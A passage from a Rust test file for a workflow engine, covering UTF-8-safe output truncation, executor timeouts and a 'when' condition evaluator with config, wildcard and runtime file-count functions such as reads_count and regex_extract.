    // a small bound still truncates with the ellipsis marker, and the byte
    // cut never splits a multi-byte character.
    let dir = tempfile::tempdir().unwrap();
    let mut state = CheckpointState::new();
    let record = JobRecord {
        selected_backend: None,
        resources: None,
        signal: None,
        rule: "unicode".to_string(),
        status: JobStatus::Failed,
        enqueued_at: None,
        started_at: None,
        finished_at: None,
        exit_code: Some(1),
        // 3-byte chars: cutting at a raw byte offset would panic mid-char.
        stdout: Some("变".repeat(200)),
        stderr: Some("héllo wörld".to_string()),
        command: None,
        retries: 0,
        skip_reason: None,
        max_rss_mb: None,
        cpu_seconds: None,
        caption: None,
    };
    // Small excerpt: shorter than the stream, truncation marker present,
    // byte budget respected (the "…\n" marker is additive metadata, 4
    // UTF-8 bytes), result valid UTF-8 (no panic).
    state.record_run(
        &record,
        &TailCapture {
            excerpt_bytes: 10,
            full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
            workdir: Some(dir.path().to_path_buf()),
        },
    );
    let out = state.rule_runs["unicode"].stdout_tail.as_deref().unwrap();
    assert!(out.contains("…\n"), "marker present: {out}");
    assert!(out.len() <= 10 + 4, "byte budget must hold");
    // Head half: 5 raw bytes cut mid-character; the boundary walk-back
    // rounds down to the first whole character. The tail half rounds
    // forward onto the last whole characters.
    let head = out.split_once('\u{2026}').unwrap().0;
    assert_eq!(head, "变", "head half is whole characters only");
    let tail_half = out
        .rsplit_once('\u{2026}')
        .unwrap()
        .1
        .trim_start_matches('\n');
    assert_eq!(tail_half, "变", "tail half is whole characters only");
    // The stderr stream is 13 bytes, so it truncates too — head "héll"
    // (byte 5 is the boundary before 'o'), tail "örld" (byte 8 starts ö).
    let err = state.rule_runs["unicode"].stderr_tail.as_deref().unwrap();
    assert_eq!(err, "héll…\nörld");

    // A stream that fits the excerpt is kept whole; the tail cap above it
    // adds nothing, so no sidecar exists.
    let mut state = CheckpointState::new();
    state.record_run(
        &record,
        &TailCapture {
            excerpt_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
            full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
            workdir: Some(dir.path().to_path_buf()),
        },
    );
    let out = state.rule_runs["unicode"].stdout_tail.as_deref().unwrap();
    assert_eq!(out, "变".repeat(200));
    assert!(state.rule_runs["unicode"].stdout_tail_sidecar.is_none());

    // Zero excerpt records nothing inline; the sidecar still carries the
    // full tail.
    let mut state = CheckpointState::new();
    state.record_run(
        &record,
        &TailCapture {
            excerpt_bytes: 0,
            full_bytes: DEFAULT_OUTPUT_TAIL_BYTES,
            workdir: Some(dir.path().to_path_buf()),
        },
    );
    assert_eq!(state.rule_runs["unicode"].stdout_tail, None);
    let rel = state.rule_runs["unicode"]
        .stdout_tail_sidecar
        .as_deref()
        .unwrap();
    let sidecar = std::fs::read_to_string(dir.path().join(rel)).unwrap();
    assert_eq!(sidecar, "变".repeat(200));
}

#[test]
fn file_is_newer_with_real_files() {
    let dir = tempfile::tempdir().unwrap();
    let older = dir.path().join("older.txt");
    let newer = dir.path().join("newer.txt");

    std::fs::write(&older, "old").unwrap();
    std::thread::sleep(std::time::Duration::from_millis(50));
    std::fs::write(&newer, "new").unwrap();

    assert!(file_is_newer(&newer, &older));
    assert!(!file_is_newer(&older, &newer));
}

#[tokio::test]
async fn execute_with_timeout() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        keep_going: true,
        retry_count: 0,
        timeout: Some(std::time::Duration::from_millis(100)),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("timeout_test", "sleep 30");

    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::TimedOut);
    assert!(record.stderr.unwrap().contains("timed out"));
}

#[test]
fn evaluate_condition_complex_expression() {
    let mut config = HashMap::new();
    config.insert("run_qc".to_string(), toml::Value::Boolean(true));
    config.insert("threads".to_string(), toml::Value::Integer(8));
    config.insert(
        "mode".to_string(),
        toml::Value::String("tumor_normal".to_string()),
    );

    assert!(evaluate_condition(
        r#"config.run_qc == true && config.threads >= 4 && config.mode == "tumor_normal""#,
        &config
    ));
}

#[test]
fn evaluate_condition_len_empty_array_issue_252() {
    // Issue #252: `config.<key>` truthiness is `Some(_) => true` for arrays,
    // so an empty array could not gate "list is non-empty". `len()` is the
    // additive escape hatch — empty-array truthiness stays untouched.
    let mut config = HashMap::new();
    config.insert(
        "gene_sets".to_string(),
        toml::Value::Array(vec![toml::Value::String("hallmark".into())]),
    );
    config.insert("empty_sets".to_string(), toml::Value::Array(vec![]));
    config.insert("samples".to_string(), toml::Value::String("abc".into()));

    // The reported gap: an empty array is truthy, so this never gated.
    assert!(
        evaluate_condition("config.empty_sets", &config),
        "array truthiness unchanged (Some(_) => true)"
    );
    // len() separates empty from non-empty.
    assert!(!evaluate_condition("len(config.empty_sets) > 0", &config));
    assert!(evaluate_condition("len(config.gene_sets) > 0", &config));
    assert!(evaluate_condition("len(config.gene_sets) >= 1", &config));
    assert!(evaluate_condition("len(config.gene_sets) == 1", &config));
    assert!(!evaluate_condition("len(config.gene_sets) == 2", &config));
    assert!(evaluate_condition("len(config.gene_sets) != 0", &config));
    // Bare len(): non-empty value.
    assert!(evaluate_condition("len(config.gene_sets)", &config));
    assert!(!evaluate_condition("len(config.empty_sets)", &config));
    // Strings count chars.
    assert!(evaluate_condition("len(config.samples) == 3", &config));
    // Absent key: 0 elements — len(...) == 0 is true, len(...) > 0 false.
    assert!(evaluate_condition("len(config.missing) == 0", &config));
    assert!(!evaluate_condition("len(config.missing) > 0", &config));
    // Non-length types (bool/number): no length — every comparison false,
    // bare len() false.
    config.insert("flag".to_string(), toml::Value::Boolean(true));
    assert!(!evaluate_condition("len(config.flag) > 0", &config));
    // Composes with the rest of the vocabulary.
    config.insert("run_qc".to_string(), toml::Value::Boolean(true));
    assert!(evaluate_condition(
        "len(config.gene_sets) > 0 && config.run_qc != false",
        &config
    ));
}

#[test]
fn evaluate_condition_len_quoted_literal_counts_characters() {
    let config = HashMap::new();
    assert!(evaluate_condition("len('a.txt') > 1", &config));
    assert!(evaluate_condition(r#"len("a.txt") == 5"#, &config));
    assert!(evaluate_condition("len('') == 0", &config));
    assert!(!evaluate_condition("len(a.txt) > 1", &config));
}

#[test]
fn evaluate_condition_with_config_prefix() {
    let mut config = HashMap::new();
    config.insert("mode".to_string(), toml::Value::String("dna".to_string()));
    config.insert(
        "min_qual".to_string(),
        toml::Value::String("30".to_string()),
    );

    // Bare key reference (truthiness)
    assert!(
        evaluate_condition("config.mode", &config),
        "truthy config.mode"
    );
    assert!(
        !evaluate_condition("config.missing", &config),
        "falsy config.missing"
    );

    // Equality comparison
    assert!(evaluate_condition(r#"config.mode == "dna""#, &config));
    assert!(!evaluate_condition(r#"config.mode == "rna""#, &config));

    // Equality with string value
    assert!(evaluate_condition(r#"config.min_qual == "30""#, &config));
    assert!(!evaluate_condition(r#"config.min_qual == "20""#, &config));

    // Mixed conditions
    config.insert("paired".to_string(), toml::Value::Boolean(true));
    assert!(evaluate_condition(
        r#"config.paired == true && config.mode == "dna""#,
        &config
    ));
}

#[test]
fn evaluate_condition_typed_integer_comparison() {
    let mut config = HashMap::new();
    config.insert("min_qual".to_string(), toml::Value::Integer(30));
    config.insert("threads".to_string(), toml::Value::Integer(8));

    assert!(evaluate_condition("config.min_qual == 30", &config));
    assert!(!evaluate_condition("config.min_qual == 20", &config));
    assert!(evaluate_condition("config.min_qual >= 20", &config));
    assert!(evaluate_condition("config.min_qual <= 30", &config));
    assert!(evaluate_condition("config.min_qual > 10", &config));
    assert!(evaluate_condition("config.min_qual < 50", &config));
    assert!(!evaluate_condition("config.min_qual >= 50", &config));
    assert!(evaluate_condition(
        "config.min_qual >= 20 && config.threads >= 4",
        &config
    ));
}

#[test]
fn evaluate_condition_typed_float_comparison() {
    let mut config = HashMap::new();
    config.insert("threshold".to_string(), toml::Value::Float(1e-5));

    assert!(evaluate_condition("config.threshold == 0.00001", &config));
    assert!(!evaluate_condition("config.threshold == 0.001", &config));
    assert!(evaluate_condition("config.threshold < 0.001", &config));
    assert!(evaluate_condition("config.threshold > 1e-10", &config));
}

#[test]
fn evaluate_condition_braced_config_placeholder_matches_bare_form() {
    // Issue #1717: `when = "{config.mode} == 'b'"` evaluated ALWAYS TRUE
    // because the braced token matched no operand form and fell through to
    // the default-Yes verdict. The braced placeholder is now normalized to
    // the bare `config.<key>` operand wherever one is accepted.
    let mut config = HashMap::new();
    config.insert("mode".to_string(), toml::Value::String("a".to_string()));
    config.insert("n".to_string(), toml::Value::Integer(4));
    config.insert("flag".to_string(), toml::Value::Boolean(true));
    config.insert(
        "items".to_string(),
        toml::Value::Array(vec![
            toml::Value::String("x".to_string()),
            toml::Value::String("y".to_string()),
        ]),
    );

    // Comparison lhs: false when mode = "a", true when mode = "b".
    assert!(!evaluate_condition("{config.mode} == 'b'", &config));
    assert!(evaluate_condition("{config.mode} != 'b'", &config));
    assert!(evaluate_condition("{config.mode} == 'a'", &config));
    assert!(evaluate_condition("{ config.mode } == 'a'", &config));
    assert!(evaluate_condition("{config.n} >= 4", &config));
    assert!(!evaluate_condition("{config.n} >= 5", &config));
    assert!(evaluate_condition("{config.flag} == true", &config));
    config.insert("mode".to_string(), toml::Value::String("b".to_string()));
    assert!(evaluate_condition("{config.mode} == 'b'", &config));
    assert!(evaluate_condition("{config.mode} == \"b\"", &config));
    assert!(!evaluate_condition("{config.mode} != 'b'", &config));

    // Negation, grouping, `&&`, `||`.
    assert!(!evaluate_condition("!({config.mode} == 'b')", &config));
    assert!(evaluate_condition(
        "{config.mode} == 'b' && {config.flag} == true",
        &config
    ));
    assert!(!evaluate_condition(
        "{config.mode} == 'b' && {config.n} > 10",
        &config
    ));
    assert!(evaluate_condition(
        "{config.mode} == 'a' || {config.mode} == 'b'",
        &config
    ));

    // `len({config.x})` and bare truthiness.
    assert!(evaluate_condition("len({config.items}) == 2", &config));
    assert!(evaluate_condition("len({config.mode}) == 1", &config));
    config.insert("flag".to_string(), toml::Value::Boolean(false));
    config.insert(
        "off_str".to_string(),
        toml::Value::String("false".to_string()),
    );
    config.insert("zero".to_string(), toml::Value::Integer(0));
    config.insert("empty".to_string(), toml::Value::String(String::new()));
    assert!(evaluate_condition("{config.mode}", &config));
    assert!(!evaluate_condition("{config.flag}", &config));
    assert!(!evaluate_condition("{config.off_str}", &config));
    assert!(!evaluate_condition("{config.zero}", &config));
    assert!(!evaluate_condition("{config.empty}", &config));

    // Undefined key fails closed for both == and !=.
    assert!(!evaluate_condition("{config.missing} == 'x'", &config));
    assert!(!evaluate_condition("{config.missing} != 'x'", &config));
    assert!(!evaluate_condition("{config.missing}", &config));

    // Quoted literals stay literals — the braces are not normalized inside quotes.
    assert!(evaluate_condition(
        "'{config.mode}' == '{config.mode}'",
        &config
    ));
    assert!(!evaluate_condition("'{config.mode}' == 'b'", &config));

    // Braced wildcard operand normalizes the same way; unbound stays false.
    let mut config = HashMap::new();
    config.insert("min".to_string(), toml::Value::Integer(2));
    let mut wildcards = HashMap::new();
    wildcards.insert("k".to_string(), "v".to_string());
    use super::process::evaluate_condition_with_wildcards;
    assert!(evaluate_condition_with_wildcards(
        "{wildcard.k} == 'v'",
        &config,
        &wildcards
    ));
    assert!(!evaluate_condition_with_wildcards(
        "{wildcard.k} == 'other'",
        &config,
        &wildcards
    ));
    assert!(evaluate_condition_with_wildcards(
        "{wildcard.k}",
        &config,
        &wildcards
    ));
    assert!(!evaluate_condition_with_wildcards(
        "{wildcard.missing}",
        &config,
        &wildcards
    ));
    assert!(!evaluate_condition_with_wildcards(
        "{wildcard.missing} != 'x'",
        &config,
        &wildcards
    ));
}

#[test]
fn evaluate_condition_wildcard_context_unpaired_control() {
    use super::process::evaluate_condition_with_wildcards;

    let config = HashMap::new();
    let mut combo = HashMap::new();
    combo.insert("pair_id".to_string(), "mini".to_string());
    combo.insert("control".to_string(), String::new());

    assert!(!evaluate_condition_with_wildcards(
        "wildcard.control != ''",
        &config,
        &combo
    ));
    assert!(evaluate_condition_with_wildcards(
        "wildcard.control == ''",
        &config,
        &combo
    ));
    assert!(evaluate_condition_with_wildcards(
        "wildcard.pair_id == 'mini' && wildcard.control == ''",
        &config,
        &combo
    ));
}

#[test]
fn evaluate_condition_wildcard_context_paired_control() {
    use super::process::evaluate_condition_with_wildcards;

    let config = HashMap::new();
    let mut combo = HashMap::new();
    combo.insert("pair_id".to_string(), "mini".to_string());
    combo.insert("control".to_string(), "mini-NC".to_string());

    assert!(evaluate_condition_with_wildcards(
        "wildcard.control != ''",
        &config,
        &combo
    ));
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.control == ''",
        &config,
        &combo
    ));
    // config and wildcard scopes compose
    let mut config2 = HashMap::new();
    config2.insert("cnv_enabled".to_string(), toml::Value::Boolean(true));
    assert!(evaluate_condition_with_wildcards(
        "config.cnv_enabled && wildcard.control != ''",
        &config2,
        &combo
    ));
}

#[test]
fn evaluate_condition_wildcard_context_missing_key_is_false() {
    use super::process::evaluate_condition_with_wildcards;

    // An unbound wildcard key cannot meet the condition: every operator
    // evaluates false (issue #85 — snparcher's
    // `when = "wildcard.input_type == 'srr'"` fired for a fastq cohort
    // with no `input_type` binding and ran `download_sra` against a
    // literal `{accession}`).
    let config = HashMap::new();
    let empty = HashMap::new();
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.control != ''",
        &config,
        &empty
    ));
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.unknown_key == 'x'",
        &config,
        &empty
    ));
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.unknown_key != 'x'",
        &config,
        &empty
    ));
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.unknown_key > '1'",
        &config,
        &empty
    ));
    // Bare truthiness of an unbound key is false too (matches
    // `config.missing`), and a bound key still works.
    assert!(!evaluate_condition_with_wildcards(
        "wildcard.unknown_key",
        &config,
        &empty
    ));
    let mut combo = HashMap::new();
    combo.insert("unknown_key".to_string(), "x".to_string());
    assert!(evaluate_condition_with_wildcards(
        "wildcard.unknown_key",
        &config,
        &combo
    ));
    assert!(evaluate_condition_with_wildcards(
        "wildcard.unknown_key == 'x'",
        &config,
        &combo
    ));
}

#[test]
fn file_exists_resolves_against_base_dir_not_cwd() {
    use super::process::evaluate_condition_with_wildcards_and_base_dir;

    // Issue #241: relative `file_exists(...)` paths must resolve against the
    // workflow root (base_dir) — the same root every other engine path uses —
    // not the engine process's current working directory.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("panel.bed"), b"chr1\t1\t100").unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // Absolute path: base_dir is irrelevant.
    let abs = dir.path().join("panel.bed");
    assert!(evaluate_condition_with_wildcards_and_base_dir(
        &format!(r#"file_exists("{}")"#, abs.display()),
        &config,
        &empty,
        Some(dir.path().join("elsewhere").as_path())
    ));

    // Relative path: resolves under base_dir, NOT process cwd.
    assert!(
        evaluate_condition_with_wildcards_and_base_dir(
            r#"file_exists("panel.bed")"#,
            &config,
            &empty,
            Some(dir.path())
        ),
        "relative path must resolve against base_dir"
    );
    assert!(
        !evaluate_condition_with_wildcards_and_base_dir(
            r#"file_exists("panel.bed")"#,
            &config,
            &empty,
            Some(dir.path().join("nonexistent-root").as_path())
        ),
        "missing root must close the gate"
    );

    // None keeps the historical process-cwd behavior.
    let cwd_relative = std::env::current_dir().expect("cwd available in tests");
    let probe = cwd_relative.join(format!(".oxo-file-exists-probe-{}", std::process::id()));
    std::fs::write(&probe, b"probe").unwrap();
    let present = evaluate_condition_with_wildcards_and_base_dir(
        &format!(r#"file_exists("{}")"#, probe.display()),
        &config,
        &empty,
        None,
    );
    let _ = std::fs::remove_file(&probe);
    assert!(present, "None must keep cwd-relative resolution");

    // Composes inside && / !.
    assert!(evaluate_condition_with_wildcards_and_base_dir(
        r#"file_exists("panel.bed") && !file_exists("missing.bed")"#,
        &config,
        &empty,
        Some(dir.path())
    ));
}

#[test]
fn runtime_when_functions_count_real_files() {
    // Issue #282: `reads_count` / `wc_lines` / `file_size` evaluate against
    // real files in the run's workdir — data-dependent gating on files a
    // previous rule produced during this run.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // Plain FASTQ: 2 records (8 lines).
    let fq = dir.path().join("sample.fq");
    std::fs::write(&fq, "@r1\nACGT\n+\nIIII\n@r2\nTGCA\n+\nIIII\n").unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq') == 2",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq') > 2",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Gzipped FASTQ counts identically (flate2 MultiGzDecoder).
    let fq_gz = dir.path().join("sample.fq.gz");
    let gz_file = std::fs::File::create(&fq_gz).unwrap();
    let mut enc = flate2::write::GzEncoder::new(gz_file, flate2::Compression::default());
    std::io::Write::write_all(
        &mut enc,
        b"@r1\nACGT\n+\nIIII\n@r2\nTGCA\n+\nIIII\n@r3\nAAAA\n+\nIIII\n",
    )
    .unwrap();
    enc.finish().unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq.gz') == 3",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Bare call: truthiness = records > 0.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq')",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // wc_lines counts plain text lines; file_size reads the file length.
    std::fs::write(dir.path().join("list.txt"), "a\nb\nc\n").unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "wc_lines('list.txt') == 3",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    let size = std::fs::metadata(dir.path().join("list.txt"))
        .unwrap()
        .len();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        &format!("file_size('list.txt') == {size}"),
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // The full operator set works against `config.` thresholds (2 records
    // vs. a threshold of 1: three comparisons pass, three fail).
    let mut typed = HashMap::new();
    typed.insert("min_reads".to_string(), toml::Value::Integer(1));
    for (expr, expected) in [
        ("reads_count('sample.fq') > config.min_reads", true),
        ("reads_count('sample.fq') >= config.min_reads", true),
        ("reads_count('sample.fq') < config.min_reads", false),
        ("reads_count('sample.fq') <= config.min_reads", false),
        ("reads_count('sample.fq') == config.min_reads", false),
        ("reads_count('sample.fq') != config.min_reads", true),
    ] {
        assert_eq!(
            evaluate_condition_with_workdir_and_base_dir(
                expr,
                &typed,
                &empty,
                Some(dir.path()),
                None
            ),
            expected,
            "operator check failed for: {expr}"
        );
    }

    // String-valued config thresholds parse as numbers too.
    let mut str_cfg = HashMap::new();
    str_cfg.insert(
        "min_reads".to_string(),
        toml::Value::String("2".to_string()),
    );
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq') >= config.min_reads",
        &str_cfg,
        &empty,
        Some(dir.path()),
        None
    ));

    // Absolute paths bypass workdir joining.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        &format!("wc_lines('{}') == 3", dir.path().join("list.txt").display()),
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Unknown file at EXECUTION time fails closed (verdict false).
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "reads_count('missing.fq') > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // The same unknown file at PLAN time defers (verdict true) — the
    // rule's producer has not run yet, so the gate must not prune it.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('missing.fq') > 0",
        &config,
        &empty,
        None,
        None
    ));

    // `{wildcard}` tokens in the path expand against the wildcard map.
    let mut wildcards = HashMap::new();
    wildcards.insert("sample".to_string(), "sample".to_string());
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "reads_count('{sample}.fq') == 2",
        &config,
        &wildcards,
        Some(dir.path()),
        None
    ));

    // Malformed comparisons (missing/unparseable threshold) fail closed.
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "reads_count('sample.fq') > config.nope",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
}

#[test]
fn regex_extract_reads_counts_from_text_reports() {
    // Issue #312: `regex_extract(path, pattern, group?)` extracts an
    // integer from a text report line — the flagstat mapped-count and
    // bcftools-stats record-count gates that no 0.17 runtime fn could
    // express.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // samtools flagstat: "100 + 0 mapped (100% : N/A)".
    std::fs::write(
        dir.path().join("flagstat.txt"),
        "100 + 0 in total (QC-passed reads + QC-failed reads)\n\
         100 + 0 mapped (100% : N/A)\n\
         0 + 0 properly paired (0% : N/A)\n",
    )
    .unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('flagstat.txt', '(\\d+) \\+ 0 mapped', 1) == 100",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('flagstat.txt', '(\\d+) \\+ 0 mapped', 1) > 100",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // bcftools stats: "SN\t0\tnumber of records:\t42".
    std::fs::write(
        dir.path().join("stats.txt"),
        "SN\t0\tnumber of samples:\t1\nSN\t0\tnumber of records:\t42\n",
    )
    .unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('stats.txt', 'number of records:\\s+(\\d+)', 1) == 42",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Group defaults to 0 (the whole match) — a pattern that matches a
    // pure number needs no explicit group.
    std::fs::write(dir.path().join("pure.txt"), "answer: 7\n").unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('pure.txt', '\\d+') == 7",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    // Explicit group 1 extracts the same value out of surrounding text.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('pure.txt', 'answer: (\\d+)', 1) == 7",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Bare call: truthiness = extracted value > 0.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('stats.txt', 'number of records:\\s+(\\d+)', 1)",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // Config thresholds work like the other runtime fns.
    let mut typed = HashMap::new();
    typed.insert("min_mapped".to_string(), toml::Value::Integer(50));
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('flagstat.txt', '(\\d+) \\+ 0 mapped', 1) >= config.min_mapped",
        &typed,
        &empty,
        Some(dir.path()),
        None
    ));

    // Fail-closed at execution time: missing file, no match, non-numeric
    // capture, and out-of-range group are all false.
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('missing.txt', '(\\d+)') > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('flagstat.txt', 'properly paired', 1) > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    std::fs::write(dir.path().join("words.txt"), "just words here\n").unwrap();
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('words.txt', '(\\w+)', 1) > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('flagstat.txt', '(\\d+)', 9) > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));

    // The same missing file at PLAN time defers — the producer has not
    // run yet.
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('missing.txt', '(\\d+)') > 0",
        &config,
        &empty,
        None,
        None
    ));

    // `{wildcard}` tokens expand like the other runtime fns.
    let mut wildcards = HashMap::new();
    wildcards.insert("sample".to_string(), "sample".to_string());
    std::fs::write(dir.path().join("sample.flagstat.txt"), "9 + 0 mapped\n").unwrap();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "regex_extract('{sample}.flagstat.txt', '(\\d+) \\+ 0 mapped', 1) == 9",
        &config,
        &wildcards,
        Some(dir.path()),
        None
    ));
}

#[test]
fn wc_lines_decompresses_gzip_like_reads_count() {
    // Issue #282 review: `wc_lines` must decompress `.gz` inputs the same
    // way `reads_count` does — the count is of the decompressed content.
    use super::process::evaluate_condition_with_workdir_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let gz = dir.path().join("list.txt.gz");
    let mut enc = flate2::write::GzEncoder::new(
        std::fs::File::create(&gz).unwrap(),
        flate2::Compression::default(),
    );
    std::io::Write::write_all(&mut enc, b"a\nb\nc\n").unwrap();
    enc.finish().unwrap();

    let config = HashMap::new();
    let empty = HashMap::new();
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "wc_lines('list.txt.gz') == 3",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
}

#[test]
fn runtime_when_defer_survives_negation_and_chaining() {
    // Issue #282 review: plan-time deferral is Kleene — `!`, `&&`, `||`
    // over a deferred atom must stay deferred (collapsed to true by the
    // wrapper), never collapse to a plan-time decision that prunes.
    use super::process::evaluate_condition_with_wildcards_and_base_dir;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // At plan time (no workdir) the file does not exist: the atom defers,
    // and its negation stays deferred too (collapsed to true by the
    // wrapper) — the pre-Kleene bug inverted it to a decided false that
    // pruned the instance.
    assert!(evaluate_condition_with_wildcards_and_base_dir(
        "!reads_count('trimmed/out.fq') > 0",
        &config,
        &empty,
        None
    ));
    assert!(!evaluate_condition_with_wildcards_and_base_dir(
        "reads_count('trimmed/out.fq') > 0 && config.enabled",
        &HashMap::from([("enabled".to_string(), toml::Value::Boolean(false))]),
        &empty,
        None
    ));
    // Deferred || No stays deferred (true), while No || No is false.
    assert!(evaluate_condition_with_wildcards_and_base_dir(
        "reads_count('trimmed/out.fq') > 0 || config.enabled",
        &HashMap::from([("enabled".to_string(), toml::Value::Boolean(false))]),
        &empty,
        None
    ));
    assert!(!evaluate_condition_with_wildcards_and_base_dir(
        "config.off || config.also_off",
        &HashMap::from([
            ("off".to_string(), toml::Value::Boolean(false)),
            ("also_off".to_string(), toml::Value::Boolean(false))
        ]),
        &empty,
        None
    ));
    // Execution time (workdir set, file still missing) is decided, not
    // deferred: fail closed, and the negation is a real negation there
    // (atom false → !atom true).
    assert!(evaluate_condition_with_workdir_and_base_dir(
        "!reads_count('trimmed/out.fq') > 0",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
}

#[test]
fn runtime_when_defers_on_pending_outputs_even_if_file_exists() {
    // Issue #282 review: at plan time, a file that is an output of this
    // run's rules is *pending* even when it exists on disk (a previous
    // run's leftover that the producer will overwrite) — the stale value
    // must not decide the gate.
    use super::process::evaluate_condition_with_wildcards_base_dir_and_pending_outputs;

    let dir = tempfile::tempdir().unwrap();
    let stale = dir.path().join("stale.txt");
    std::fs::write(&stale, "x\n").unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();
    // Plan time resolves atom paths against the process cwd; the test uses
    // absolute paths so the tempdir file is the one being read.
    let stale = stale.display().to_string();

    // Stale leftover matching a pending output pattern defers (true), even
    // though the file exists and its real value is 1.
    assert!(
        evaluate_condition_with_wildcards_base_dir_and_pending_outputs(
            &format!("wc_lines('{stale}') == 1"),
            &config,
            &empty,
            None,
            &["results/{name}.txt".to_string()]
        )
    );
    // A concrete pending path defers too.
    assert!(
        evaluate_condition_with_wildcards_base_dir_and_pending_outputs(
            &format!("wc_lines('{stale}') == 1"),
            &config,
            &empty,
            None,
            std::slice::from_ref(&stale)
        )
    );
    // The same file with NO pending match reads its real value.
    assert!(
        !evaluate_condition_with_wildcards_base_dir_and_pending_outputs(
            &format!("wc_lines('{stale}') == 3"),
            &config,
            &empty,
            None,
            &["other/{name}.txt".to_string()]
        )
    );
    // Execution time ignores pending outputs entirely (workdir set): the
    // real value decides.
    assert!(!evaluate_condition_with_workdir_and_base_dir(
        "wc_lines('stale.txt') == 3",
        &config,
        &empty,
        Some(dir.path()),
        None
    ));
}

#[test]
fn plan_time_runtime_dependencies_explain_missing_flag_drops() {
    // Issue #1625: the warning probe reports the runtime file path only
    // when the plan-time drop actually depended on an undecidable runtime
    // atom. Baked per-instance conditions stand in for expansion output.
    use super::process::plan_time_runtime_file_dependencies;

    let dir = tempfile::tempdir().unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // Missing `file_exists` target: decided false at plan time, undecided
    // when the target is treated as a future producer output.
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "'bam' == 'bam' && file_exists('results/reference/.long_contig.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        Some(vec!["results/reference/.long_contig.flag".to_string()])
    );
    // A non-matching wildcard already closes the gate — the missing file
    // is not the cause, so no warning.
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "'fastq' == 'bam' && file_exists('results/reference/.long_contig.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        None
    );
    // A plan-time true condition never dropped the instance.
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "!file_exists('results/reference/.long_contig.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        None
    );
    // Pre-creating the flag makes the gate decided (kept instance).
    let flag = dir.path().join("results/reference/.long_contig.flag");
    std::fs::create_dir_all(flag.parent().unwrap()).unwrap();
    std::fs::write(&flag, b"").unwrap();
    assert_eq!(
        plan_time_runtime_file_dependencies(
